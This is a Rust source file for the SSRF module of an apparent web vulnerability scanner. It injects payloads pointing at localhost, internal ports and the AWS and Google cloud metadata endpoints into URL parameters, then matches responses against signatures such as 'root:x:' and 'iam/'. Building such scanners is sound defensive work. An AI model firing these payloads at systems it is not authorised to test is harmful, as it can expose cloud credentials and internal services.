use anyhow::Result;

use super::htmlctx;
use url::Url;

use crate::client::HttpClient;
use crate::output::{Finding, Severity};
use super::Scanner;

pub struct SsrfScanner;

impl SsrfScanner {
    pub fn new() -> Self {
        Self
    }
}

const SSRF_PAYLOADS: &[(&str, &[&str])] = &[
    ("http://127.0.0.1", &["root:x:", "localhost", "127.0.0.1"]),
    ("http://localhost", &["root:x:", "localhost"]),
    ("http://[::1]", &["root:x:", "localhost"]),
    ("http://0.0.0.0", &["root:x:", "localhost"]),
    ("http://127.0.0.1:80", &["root:x:", "localhost"]),
    ("http://127.0.0.1:443", &["root:x:", "localhost"]),
    ("http://127.0.0.1:22", &["SSH", "OpenSSH"]),
    ("http://169.254.169.254/latest/meta-data/", &["ami-id", "instance-id", "local-hostname", "iam/"]),
    ("http://metadata.google.internal/computeMetadata/v1/", &["computeMetadata", "project-id", "service-accounts"]),
];

const SSRF_PARAM_NAMES: &[&str] = &[
    "url", "uri", "path", "dest", "redirect", "target", "proxy",
    "domain", "site", "html", "val", "feed", "host",
    "to", "out", "view", "dir", "show", "navigation", "open",
    "file", "document", "folder", "php_path", "doc", "img",
    "filename", "rurl", "return", "next", "data", "reference", "src",
];

#[async_trait::async_trait]
impl Scanner for SsrfScanner {
    fn name(&self) -> &str {
        "ssrf"
    }

    async fn scan(&self, client: &HttpClient, url: &str) -> Result<Vec<Finding>> {
        let mut findings = Vec::new();
        let parsed = match Url::parse(url) {
            Ok(u) => u,
            Err(_) => return Ok(findings),
        };

        let params: Vec<(String, String)> = parsed.query_pairs().map(|(k, v)| (k.to_string(), v.to_string())).collect();
        if params.is_empty() {
            return Ok(findings);
        }

        // Fetch baseline to filter out pre-existing strings
        let baseline = match client.get(url).await {
            Ok(r) => r.text().await.unwrap_or_default(),
            Err(_) => return Ok(findings),
        };

        // Deduplicate param names
        let mut seen_params = std::collections::HashSet::new();
        let unique_params: Vec<&String> = params.iter()
            .map(|(k, _)| k)
            .filter(|k| seen_params.insert(k.to_string()))
            .collect();

        for &param_name in &unique_params {
            let name_lower = param_name.to_lowercase();
            let is_interesting = SSRF_PARAM_NAMES.iter().any(|p| name_lower.contains(p));
            if !is_interesting {
                continue;
            }

            for (payload, signatures) in SSRF_PAYLOADS {
                let test_url = replace_param(url, param_name, payload);

                if let Ok(resp) = client.get(&test_url).await {
                    let status = resp.status().as_u16();
                    if let Ok(body) = resp.text().await {
                        for sig in *signatures {
                            if body.contains(sig) && !baseline.contains(sig) {
                                // Check if the signature only appears inside URL-reflected contexts
                                // (the payload URL echoed back in links, meta tags, etc.)
                                if is_signature_only_reflected(&body, sig, payload) {
                                    continue;
                                }
                                // For cloud metadata, require specific keys
                                if payload.contains("169.254") || payload.contains("metadata.google") {
                                    findings.push(Finding {
                                        finding_type: "ssrf".to_string(),
                                        severity: Severity::Critical,
                                        url: test_url.clone(),
                                        method: Some("GET".to_string()),
                                        parameter: Some(param_name.clone()),
                                        payload: Some(payload.to_string()),
                                        evidence: Some(format!("Cloud metadata: {sig}")),
                                        status_code: Some(status),
                                        extra: None,
                                    });
                                    break;
                                }
                                // Confirm with a benign value — sig must NOT appear
                                let confirm_url = replace_param(url, param_name, "https://huss-safe-test.invalid");
                                let confirm_has_sig = if let Ok(cr) = client.get(&confirm_url).await {
                                    if let Ok(cb) = cr.text().await { cb.contains(sig) } else { false }
                                } else { false };
                                if confirm_has_sig {
                                    continue;
                                }
                                // For localhost/127.0.0.1, check response differs significantly
                                let size_diff = (body.len() as i64 - baseline.len() as i64).abs();
                                if size_diff > 200 {
                                    findings.push(Finding {
                                        finding_type: "ssrf".to_string(),
                                        severity: Severity::Critical,
                                        url: test_url.clone(),
                                        method: Some("GET".to_string()),
                                        parameter: Some(param_name.clone()),
                                        payload: Some(payload.to_string()),
                                        evidence: Some(format!(
                                            "Internal response signature: {sig} (body diff: {}B)",
                                            size_diff
                                        )),
                                        status_code: Some(status),
                                        extra: None,
                                    });
                                    break;
                                }
                            }
                        }
                    }
                }
            }
        }

        Ok(findings)
    }
}

fn is_signature_only_reflected(body: &str, sig: &str, payload: &str) -> bool {
    let payload_encoded = urlencoding::encode(payload).to_string();
    let payload_json = payload.replace('/', "\\/");
    for (idx, _) in body.match_indices(sig) {
        let start = htmlctx::floor_boundary(body, idx.saturating_sub(300));
        let end = htmlctx::ceil_boundary(body, (idx + sig.len() + 300).min(body.len()));
        let context = &body[start..end];
        // Check if the payload URL (or encoded form) appears nearby
        let has_payload_nearby = context.contains(payload)
            || context.contains(&payload_encoded)
            || context.contains(&payload_json)
            || context.contains("%2F%2F127.0.0.1")
            || context.contains("%2F%2Flocalhost")
            || context.contains("http%3A")
            || context.contains("http:\\/\\/")
            || context.contains("%252F%252F127.0.0.1")
            || context.contains("%252F%252Flocalhost")
            || context.contains("http%253A");
        if has_payload_nearby {
            continue;
        }
        // Check if sig appears inside an HTML attribute
        let before = &body[start..idx];
        let before_lower = before.to_lowercase();
        let in_attr_tag = ["value=", "href=", "src=", "action=", "content="];
        let in_attr = in_attr_tag.iter().any(|attr| {
            if let Some(pos) = before_lower.rfind(attr) {
                before_lower.rfind('>').map(|gt| pos > gt).unwrap_or(true)
            } else {
                false
            }
        });
        if in_attr {
            continue;
        }
        // Check if sig is inside a JSON string (preceded by a quote + key)
        let in_json = before.contains("\"currentQuery\"")
            || before.contains("\"currentPath\"")
            || before.contains("\"page\":")
            || (before.rfind('"').is_some() && context.contains("\":"));
        if in_json {
            continue;
        }
        // This occurrence is not reflected — real SSRF evidence
        return false;
    }
    true
}

fn replace_param(url: &str, param: &str, value: &str) -> String {
    if let Ok(mut parsed) = Url::parse(url) {
        let pairs: Vec<(String, String)> = parsed
            .query_pairs()
            .map(|(k, v)| {
                if k == param {
                    (k.to_string(), value.to_string())
                } else {
                    (k.to_string(), v.to_string())
                }
            })
            .collect();

        parsed.query_pairs_mut().clear();
        for (k, v) in pairs {
            parsed.query_pairs_mut().append_pair(&k, &v);
        }
        parsed.to_string()
    } else {
        url.to_string()
    }
}
